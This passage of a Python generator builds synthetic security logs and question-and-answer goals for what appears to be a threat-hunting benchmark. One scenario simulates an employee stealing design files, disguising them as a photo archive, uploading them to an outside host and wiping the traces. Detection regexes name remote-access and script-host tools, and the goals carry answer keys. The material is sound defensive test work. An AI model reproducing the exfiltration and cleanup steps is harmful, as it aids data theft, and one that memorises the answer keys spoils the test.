                    "with a Startup shortcut, which calls 198.51.100.77:8443, knocks on qs-maps and survives the restart at "
                    "10:52.",
                    ("2026-10-08 08:00", "2026-10-08 12:00"), rows, parts, goals)


def paper_trail(seed: int = 63) -> Scenario:
    log = EvalLog(seed, datetime(2026, 10, 14))
    end = log.at(16, 59)
    fs, vault = Pc(Host("OB-FS-01", "10.70.3.16"), SYSTEM), Host("ob-vault", "10.70.3.27")
    site = Site(log, "10.70.3", ".16", ["198.51.100.131", "198.51.100.140", "198.51.100.146", "198.51.100.153",
                                        "198.51.100.172", "198.51.100.188", "203.0.113.82"], "198.51.100.167", "firefox", {
        "quotebench": PF + r"\Quotebench\quotebench.exe", "buyledger": PF + r"\Buyledger\buyledger.exe",
        "keelwright": PF + r"\Keelwright 12\keelwright.exe",
        "parcelsetup": r"C:\Users\r.haddix\Downloads\ParcelNestSetup.exe",
        "parcelnest": r"C:\Users\r.haddix\AppData\Local\ParcelNest\parcelnest.exe"})
    at = site.at
    haddix = Pc(Host("OB-SALES-03", "10.70.12.33"), "OSTERBY\\r.haddix", (
        "Boat_show_stand.pptx", "Customer_visits.xlsx", "Offer_OB-38_Lindhagen.docx", "Show_tickets.pdf",
        "Hotel_booking.pdf"), (("quotebench", "10.70.3.40", 8443),))
    vancek = Pc(Host("OB-DESIGN-01", "10.70.12.41"), "OSTERBY\\t.vancek", (
        "Design_review_OB-41.docx", "Weights_OB-41.xlsx", "Rudder_supplier.pdf", "Paint_codes.pdf"),
        (("keelwright", "10.70.3.40", 27010),))
    abiola = Pc(Host("OB-HR-02", "10.70.12.52"), "OSTERBY\\n.abiola", (
        "Interview_plan_week42.docx", "Holiday_calendar.xlsx", "Safety_course.pptx", "Application_letter.pdf",
        "Training_offer.pdf", "Room_plan.pdf"))
    corrigan = Pc(Host("OB-BUY-04", "10.70.12.64"), "OSTERBY\\s.corrigan", (
        "Resin_price_list.xlsx", "Order_letter_Tarnwood.docx", "Delivery_note_8815.pdf", "Gelcoat_prices.pdf"),
        (("buyledger", "10.70.3.40", 8443),))

    site.work(haddix, at(12, 41, 12), at(16, 21), 2.9)
    site.work(vancek, at(12, 30, 25), end, 2.5)
    site.work(abiola, at(12, 52, 8), at(16, 40), 2.6)
    site.work(corrigan, at(12, 33, 40), end, 2.6)
    site.idle(fs, at(12, 31, 3), end, 8)
    # the file server: what people save there, and a copy to another disk every two hours
    saved = [r"Purchasing\Resin_price_list.xlsx", r"Design\Reviews\OB-41_review.docx", r"Office\Holiday_calendar.xlsx",
             r"Sales\Customer_visits.xlsx", r"Purchasing\Orders_october.xlsx", r"Design\Reviews\OB-41_weights.xlsx"]
    for t in site.times(at(12, 37, 9), end, 13, 0.6):
        site.file(t, fs, "System", "D:\\Shares\\" + log.rng.choice(saved))
    for h in (13, 15):
        site.start(at(h, 0, 2), fs, "robocopy", r"D:\Shares E:\Daily\2026-10-14 /MIR /R:1 /LOG:E:\Daily\last.log", "netsvcs")
        for k, name in enumerate(saved[:4]):
            site.file(at(h, 0, 6 + 2 * k), fs, "robocopy", "E:\\Daily\\2026-10-14\\" + name)
    for h in (13, 14, 15, 16):
        site.start(at(h, 30, 1), fs, "cmd", r"/c C:\Jobs\quota-report.cmd", "netsvcs")
        site.start(at(h, 30, 3), fs, "powershell", r"-NoProfile -File C:\Jobs\share-usage.ps1", "cmd")
        site.file(at(h, 30, 9), fs, "powershell", rf"C:\Jobs\reports\usage_{h}30.csv")
    # the designer's drawings, and the moulds she sends to the archive server
    t = at(12, 48, 15)
    site.start(t, vancek, "keelwright", r'"H:\Hulls\OB-41_lines_plan.dwg"')
    site.dll(t + sec(0.8), vancek, "keelwright", PF + r"\Keelwright 12\addins\fairing.dll", signed=False)
    for h, m in ((13, 6), (13, 49), (14, 27), (15, 18), (16, 2)):
        site.file(at(h, m, 21), vancek, "keelwright",
                  rf"C:\Users\t.vancek\AppData\Local\Keelwright\autosave\OB-41_{h}{m:02}.dwg")
    for h, m, long in ((13, 12, 9), (15, 34, 14)):
        site.ssh(at(h, m, 33), vancek, "winscp", "tvancek@ob-vault", vault, "tvancek", long)
    site.file(at(14, 41, 8), corrigan, "firefox", r"C:\Users\s.corrigan\Downloads\Tarnwood_catalogue.zip")
    site.start(at(14, 41, 30), corrigan, "7zG", r'x -o"C:\Users\s.corrigan\Downloads\Tarnwood_catalogue" '
               r'"C:\Users\s.corrigan\Downloads\Tarnwood_catalogue.zip"')
    site.file(at(14, 41, 33), corrigan, "7zG", r"C:\Users\s.corrigan\Downloads\Tarnwood_catalogue\Laminates.pdf")
    site.job([vault], "millcam", "10.70.9.15", at(12, 35, 50), end, 18)  # the milling machine fetches its programs
    site.job([vault], "hostcfg", "10.70.3.70", at(12, 55, 10), end, 60)
    for h, m, long in ((13, 57, 11), (16, 12, 18)):
        site.login(at(h, m, 14), vault, "ekoski", "10.70.12.90", long)

    # r.haddix
    tapes = haddix.home + r"\Music\mixtapes"
    site.start(at(13, 21, 40), haddix, "cmd")
    t = at(13, 22, 31)
    site.start(t, haddix, "robocopy", rf"\\OB-FS-01\Design\Hulls {tapes}\hulls /E /R:1 /W:1", "cmd")
    hulls = ("OB-34_lines_plan.dwg", "OB-34_keel_section.dwg", "OB-38_lines_plan.dwg", "OB-38_deck_layout.dwg",
             "OB-41_lines_plan.dwg", "OB-41_rudder_stock.dwg", "OB-41_laminate_schedule.xlsx", "Hull_tolerances.pdf")
    for k, name in enumerate(hulls):
        site.connect(t + sec(0.6 + 5 * k), haddix, "System", fs.host.ip, 445)
        site.file(t + sec(1.5 + 5 * k), haddix, "robocopy", rf"{tapes}\hulls\{name}")
    t = at(13, 41, 5)
    site.start(t, haddix, "scp", rf"-r ob-vault:/srv/moulds/2026 {tapes}\plugs", "cmd")
    site.ssh(t + sec(0.3), haddix, "ssh", '-x -oPermitLocalCommand=no -oRequestTTY=no -s -- ob-vault sftp',
             vault, "rhaddix", 3.2, "password", "scp")
    for k, name in enumerate(("OB-38_hull_mould.stp", "OB-38_deck_mould.stp", "OB-41_hull_mould.stp", "OB-41_deck_mould.stp",
                              "OB-41_mill_path.nc")):
        site.file(t + sec(14 + 31 * k), haddix, "scp", rf"{tapes}\plugs\{name}")
    t = at(14, 4, 48)
    archive = "regatta_photos.7z"
    site.start(t, haddix, "7z", rf"a -p -mhe=on {haddix.home}\Downloads\{archive} {tapes}", "cmd")
    site.file(t + sec(9), haddix, "7z", rf"{haddix.home}\Downloads\{archive}")
    site.file(at(14, 17, 20), haddix, "firefox", haddix.home + r"\Downloads\ParcelNestSetup.exe")
    t = at(14, 18, 2)
    site.start(t, haddix, "parcelsetup")
    for s, name in ((4, "parcelnest.exe"), (4.3, "pnsync.dll"), (4.7, "uninstall.exe")):
        site.file(t + sec(s), haddix, "parcelsetup", rf"{haddix.home}\AppData\Local\ParcelNest\{name}")
    site.start(t + sec(9), haddix, "parcelnest", "--first-run", "parcelsetup")
    site.dll(t + sec(9.8), haddix, "parcelnest", haddix.home + r"\AppData\Local\ParcelNest\pnsync.dll", signed=False)
    site.connect(t + sec(12), haddix, "parcelnest", "203.0.113.70", 443)
    t = at(14, 31, 10)
    site.file(t, haddix, "explorer", rf"{haddix.home}\ParcelNest\{archive}")
    for start, stop, minutes in ((t + sec(3), log.at(15, 4), 0.8), (log.at(15, 8), log.at(16, 22), 6)):
        for t in site.times(start, stop, minutes):
            site.connect(t, haddix, "parcelnest", "203.0.113.70", 443)
    site.start(at(15, 11, 17), haddix, "cmd", rf"/c rmdir /s /q {tapes}")
    site.start(at(15, 11, 52), haddix, "cmd", rf"/c del /q {haddix.home}\Downloads\{archive}")
    site.start(at(15, 12, 30), haddix, "powershell", "-NoProfile -Command Clear-RecycleBin -Force")

    rows = log.rows()
    pc = "Computer=OB-SALES-03 "
    parts = {
        "hull_copy": Part(has(rows, pc, "robocopy.exe", "mixtapes\\hulls"), ["Design\\Hulls", "mixtapes\\hulls"]),
        "archive_login": Part(has(rows, "ob-vault", "Accepted password for rhaddix from 10.70.12.33 "),
                              ["rhaddix", "10.70.12.33"]),
        "mould_copy": Part(has(rows, pc, "OpenSSH\\scp.exe", "mixtapes\\plugs"), ["/srv/moulds", "scp.exe"]),
        "packing": Part(has(rows, pc, "EventID=1 ", "7z.exe", "mixtapes"), ["7z.exe"]),
        "install": Part(has(rows, pc, "ParcelNestSetup.exe"), ["ParcelNestSetup.exe"]),
        "sync": Part(has(rows, pc, "DestinationIp=203.0.113.70 "), ["parcelnest.exe", "203.0.113.70"]),
        "cleanup": Part(has(rows, pc, "rmdir /s") + has(rows, pc, "del /q") + has(rows, pc, "Clear-RecycleBin"),
                        ["rmdir", "del /q", "Clear-RecycleBin"]),
    }
    goals = [
        Goal("paper_archive", "value", f"A backup of a sales PC contains {archive}. Are those really photos? If not, what "
             f"is in it?",
             "No: r.haddix packed C:\\Users\\r.haddix\\Music\\mixtapes into it with 7z.exe at 14:04, with a password. That "
             "folder held hull drawings copied from \\\\OB-FS-01\\Design\\Hulls at 13:22 and mould files fetched from "
             "ob-vault at 13:41.",
             ["packing", "hull_copy"], archive),
        Goal("paper_chatty_pc", "value", "OB-SALES-03 has been unusually busy on the network since half past two. Which "
             "program is that, and who is at the other end?",
             "parcelnest.exe, a file-sync program in r.haddix's own profile, with 203.0.113.70 on port 443: every minute "
             "from 14:31 to 15:04, then every few minutes until about 16:20.", ["sync"], "OB-SALES-03"),
        Goal("paper_private_program", "open", "I suspect one of the staff installed something private on a work PC this "
             "afternoon. Is that so, and what was it?",
             "Yes: r.haddix on OB-SALES-03 downloaded ParcelNestSetup.exe with Firefox at 14:17 and ran it at 14:18; it "
             "installed parcelnest.exe in his profile.", ["install"]),
        Goal("paper_tracks", "open", "Any sign of a person covering their tracks this afternoon?",
             "Yes: at 15:11-15:12 r.haddix on OB-SALES-03 removed the folder Music\\mixtapes and the archive in Downloads, "
             "and emptied the recycle bin.", ["cleanup"]),
        Goal("paper_moulds", "cross", "The archive server with the mould files let in someone from sales today. Which PC "
             "were they at, and what did they take?",
             "r.haddix logged in to ob-vault as rhaddix with a password at 13:41 from 10.70.12.33, which is OB-SALES-03, "
             "and copied /srv/moulds/2026 with scp.exe into C:\\Users\\r.haddix\\Music\\mixtapes\\plugs.",
             ["archive_login", "mould_copy"]),
        Goal("paper_salaries", "none", "HR worries about Salary_Bands_2026.xlsx. Was it opened, copied or sent by anybody "
             "since lunch?",
             "No trace of that file, or of any other file about pay, on any machine.", [], "Salary_Bands_2026.xlsx",
             [r"salar", r"payroll|payslip|\bwages?\b|pay_?(band|grade|scale)|bonus"], ["salary", "salary_bands_2026.xlsx"]),
    ]
    return Scenario("paper_trail", "r.haddix of sales copies hull drawings (OB-FS-01) and mould files (ob-vault) to "
                    "OB-SALES-03, packs them as regatta_photos.7z, uploads that with a private sync program to "
                    "203.0.113.70, and deletes the copies.",
                    ("2026-10-14 12:30", "2026-10-14 17:00"), rows, parts, goals)


def busy_day(seed: int = 64) -> Scenario:
    log = EvalLog(seed, datetime(2026, 10, 12))
    end = log.at(11, 29)
    old, new, prn = Host("mf-store1", "10.76.3.11"), Host("mf-store2", "10.76.3.12"), Host("mf-print", "10.76.3.25")
    site = Site(log, "10.76.3", ".14", ["198.51.100.195", "198.51.100.201", "198.51.100.208", "198.51.100.214",
                                        "198.51.100.247", "203.0.113.101", "203.0.113.119"], "198.51.100.222", "chrome", {
        "shiftplan": PF + r"\Shiftplan\shiftplan.exe", "tallyboard": PF + r"\Tallyboard\tallyboard.exe",
        "depotagent": PF + r"\DepotAgent\depotagent.exe", "gatewalk": r"C:\Tools\Gatewalk\gatewalk.exe"})
    at = site.at
    shift = (("shiftplan", "10.76.3.40", 8443),)
    peel = Pc(Host("MF-DISP-1", "10.76.5.30"), "MILLFOLD\\w.peel", (
        "Truck_slots.xlsx", "Loading_dock_rules.docx", "Waybill_20931.pdf", "Waybill_20934.pdf", "Gate_rules.pdf"), shift)
    ostrava = Pc(Host("MF-DISP-2", "10.76.5.31"), "MILLFOLD\\j.ostrava", (
        "Pallet_count.xlsx", "Carrier_contacts.docx", "Week_plan.pptx", "Waybill_20940.pdf", "Waybill_20947.pdf"), shift)
    nakata = Pc(Host("MF-BOOK-1", "10.76.5.44"), "MILLFOLD\\c.nakata", (
        "Ledger_october.xlsx", "Reminder_letter.docx", "Invoice_7702.pdf", "Invoice_7710.pdf", "Bank_letter.pdf"))
    brandvold = Pc(Host("MF-IT-01", "10.76.9.40"), "MILLFOLD\\a.brandvold", (
        "Move_checklist.xlsx", "Storage_plan.docx", "Switch_manual.pdf", "Floor_plan.pdf", "Cabling_quote.pdf"))
    tally = (("tallyboard", "10.76.3.40", 9443),)

    def rollout(t: datetime, pc: Pc) -> Pc:
        """The software agent installs Tallyboard; returns the PC with the new program on it."""
        site.connect(t, pc, "depotagent", "10.76.3.14", 445)
        site.start(t + sec(5), pc, "msiexec", r"/i \\10.76.3.14\packages\Tallyboard-4.2.msi /qn /norestart", "depotagent",
                   SYSTEM)
        for s, name in ((12, "tallyboard.exe"), (12.4, "tallycore.dll"), (13, "readme.txt")):
            site.file(t + sec(s), pc, "msiexec", rf"{PF}\Tallyboard\{name}")
        return replace(pc, own=pc.own + tally)

    def depot(t: datetime, pc: Pc) -> None:  # the agent is a service
        site.boot(t, pc)
        site.start(t + sec(6), pc, "depotagent", "--service", "services", SYSTEM)

    # the PCs: first hours, rollout, and for the two in dispatch the move to the other floor
    days = ((peel, (7, 41, 8), (8, 41, 20), (9, 11, 30), (9, 38, 14), "10.76.7.30"),
            (ostrava, (7, 52, 31), (8, 44, 26), (9, 47, 10), (10, 16, 40), "10.76.7.31"),
            (nakata, (8, 3, 17), (8, 47, 33), None, None, ""), (brandvold, (7, 34, 45), (8, 52, 39), None, None, ""))
    for pc, on, install, off, back, ip in days:
        depot(at(*on), pc)
        site.work(pc, at(*on) + sec(150), at(*install) - sec(20), 2.3)
        if pc is ostrava:
            site.ssh(at(8, 24, 10), pc, "winscp", "jostrava@mf-store1", old, "jostrava", 9, "password")
        if pc is brandvold:
            site.ssh(at(8, 4, 20), pc, "ssh", "abrandvold@mf-store2", new, "abrandvold", 6)
            site.ssh(at(8, 12, 36), pc, "ssh", 'abrandvold@mf-store1 "sudo /usr/local/sbin/move-share.sh --from /srv/share '
                     '--to mf-store2:/srv/share --every 6m"', old, "abrandvold", 1.5)
        pc = rollout(at(*install), pc)
        site.work(pc, at(*install) + sec(70), at(*off) if off else end, 2.3)
        if off:
            pc = replace(pc, host=Host(pc.host.name, ip))
            depot(at(*back), pc)
            site.work(pc, at(*back) + sec(140), end, 2.3)
        if pc.user == ostrava.user:  # no account on the new server yet
            site.start(at(10, 41, 3), pc, "winscp", "jostrava@mf-store2")
            for s in (5, 19):
                port = site.connect(at(10, 41, s), pc, "winscp", new.ip, 22)
                log.sshd(at(10, 41, s + 2), new, f"Invalid user jostrava from {pc.host.ip} port {port}")
                log.sshd(at(10, 41, s + 7), new,
                         f"Failed password for invalid user jostrava from {pc.host.ip} port {port} ssh2")
            site.ssh(at(11, 9, 12), pc, "winscp", "jostrava@mf-store2", new, "jostrava", 10, "password")

    # the admin's port check, once a month
    site.start(at(10, 29, 12), brandvold, "cmd")
    t = at(10, 30, 4)
    report = r"C:\Tools\Gatewalk\reports\servers_2026-10-12.csv"
    site.start(t, brandvold, "gatewalk",
               rf"--hosts C:\Tools\Gatewalk\servers.txt --ports 22,80,139,443,445,631 --report {report}", "cmd")
    for i, (last, server) in enumerate(((5, None), (8, None), (11, old), (12, new), (14, None), (25, prn))):
        for k, port in enumerate((22, 80, 139, 443, 445, 631)):
            u = t + sec(1.2 + 4 * i + 0.6 * k)
            client = site.connect(u, brandvold, "gatewalk", f"10.76.3.{last}", port)
            if port == 22 and server:
                log.sshd(u + sec(0.4), server, f"Connection closed by {brandvold.host.ip} port {client} [preauth]")
    site.file(t + sec(27), brandvold, "gatewalk", report)

    # the Linux servers
    for t in site.times(at(8, 14, 2), log.at(11, 20), 6, 0.02):
        site.login(t, new, "sharemover", old.ip, log.rng.uniform(0.6, 3))
    site.job([old, new, prn], "cfgrun", "10.76.3.60", at(7, 45, 30), end, 60)
    site.ssh(at(10, 57, 48), brandvold, "ssh", "abrandvold@mf-store2", new, "abrandvold", 8)
    site.ssh(at(9, 20, 15), brandvold, "ssh", "abrandvold@mf-print", prn, "abrandvold", 5)

    rows = log.rows()
    parts = {
        "new_address": Part(has(rows, "SourceIp=10.76.7.31 "), ["MF-DISP-2"]),
        "old_address": Part(has(rows, "Computer=MF-DISP-2 ", "SourceIp=10.76.5.31 "), ["10.76.5.31"]),
        "port_check": Part(has(rows, "Computer=MF-IT-01 ", "Image=C:\\Tools\\Gatewalk\\gatewalk.exe"), ["gatewalk.exe"]),
        "copies": Part(has(rows, "mf-store2", "Accepted publickey for sharemover from 10.76.3.11 "), ["sharemover"]),
        "kickoff": Part(has(rows, "Computer=MF-IT-01 ", "move-share.sh"), ["move-share"]),
    }
    goals = [
        Goal("busy_address", "value", "10.76.7.31 is missing from our address list. Which PC is using it, and has it always "
             "had that one?",
             "MF-DISP-2 (j.ostrava), since it was switched on again at 10:16. Until about 09:45 the same PC had 10.76.5.31: "
             "it moved to another network, like MF-DISP-1 a little earlier.", ["new_address", "old_address"], "10.76.7.31"),
        Goal("busy_ports", "open", "Did something go round our servers testing which ports are open? If so, should I worry?",
             "Yes, but it is harmless: at 10:30 the admin a.brandvold ran C:\\Tools\\Gatewalk\\gatewalk.exe on MF-IT-01 "
             "against a list of six servers and wrote a report; it took half a minute and logged in nowhere.",
             ["port_check"]),
        Goal("busy_storage", "cross", "Since shortly after eight the new storage server gets a login every few minutes. "
             "Where do those come from, and who set that going?",
             "They are key logins of sharemover from 10.76.3.11, the old server mf-store1: a copy of the shared files every "
             "six minutes. a.brandvold started it at 08:12 from MF-IT-01 with move-share.sh over ssh.",
             ["copies", "kickoff"]),
        Goal("busy_leaver", "none", "k.lomax gave back the badge last Friday. Is that account still being used anywhere "
             "this morning?",
             "No: the name appears on no machine.", [], "k.lomax", [r"lomax"], ["lomax"]),
        Goal("busy_remote", "none", "With everybody moving desks: did anyone operate a colleague's PC by remote desktop or "
             "a screen-sharing tool?",
             "No: there is no remote-desktop or VNC connection and no such program on any PC.", [], "",
             [r"DestinationPort=(3389|5900|5901|5938|7070|5985|5986)\b",
              r"mstsc|rdpclip|TermService|tscon|msra\.exe|quick_?assist|winrs|wsmprov",
              r"teamviewer|anydesk|vnc|rustdesk|screenconnect|splashtop|logmein|dameware|psexec|teams|zoom"],
             ["remote", "screen", "rdp", "vnc"]),
        Goal("busy_documents", "none", "Has opening a document or a mail attachment set off a script or a command prompt on "
             "any of the PCs?",
             "No: Outlook only opened PDF attachments in Acrobat, and no script host ran at all.", [], "",
             [r"ParentImage=[^=]*\\(WINWORD|EXCEL|POWERPNT|Acrobat)\.EXE",
              r"Image=[^=]*\\(powershell|pwsh|wscript|cscript|mshta|regsvr32|rundll32)\.exe",
              r"Image=[^=]*\\cmd\.exe .*ParentImage=[^=]*\\OUTLOOK\.EXE",
              r"\.(docm|xlsm|js|vbs|hta|lnk|ps1|bat)\b"],
             ["document", "attachment", "macro", "script", "command prompt", "office"]),
    ]
    return Scenario("busy_day", "Nothing bad: MF-DISP-1 and -2 move and get new addresses, Tallyboard is rolled out by the "
                    "software agent, a.brandvold runs the in-house port check, and mf-store1's files are copied to "
                    "mf-store2.",
                    ("2026-10-12 07:30", "2026-10-12 11:30"), rows, parts, goals)


SCENARIOS = (contractor, usb_tool, paper_trail, busy_day)


def main(argv: list[str] | None = None) -> int:
    ap = argparse.ArgumentParser(description=__doc__.split("\n\n")[0])
    ap.add_argument("--out", type=Path, default=Path("data/eval2"))
    args = ap.parse_args(argv)
    scenarios = [make() for make in SCENARIOS]
    if found := problems(scenarios):
        print("\n".join(found))
        return 1
    for sc in scenarios:
        write(args.out, sc)
        print(f"wrote {len(sc.rows)} lines and {len(sc.goals)} goals to {args.out / sc.name}")
    return 0


if __name__ == "__main__":
    sys.exit(main())
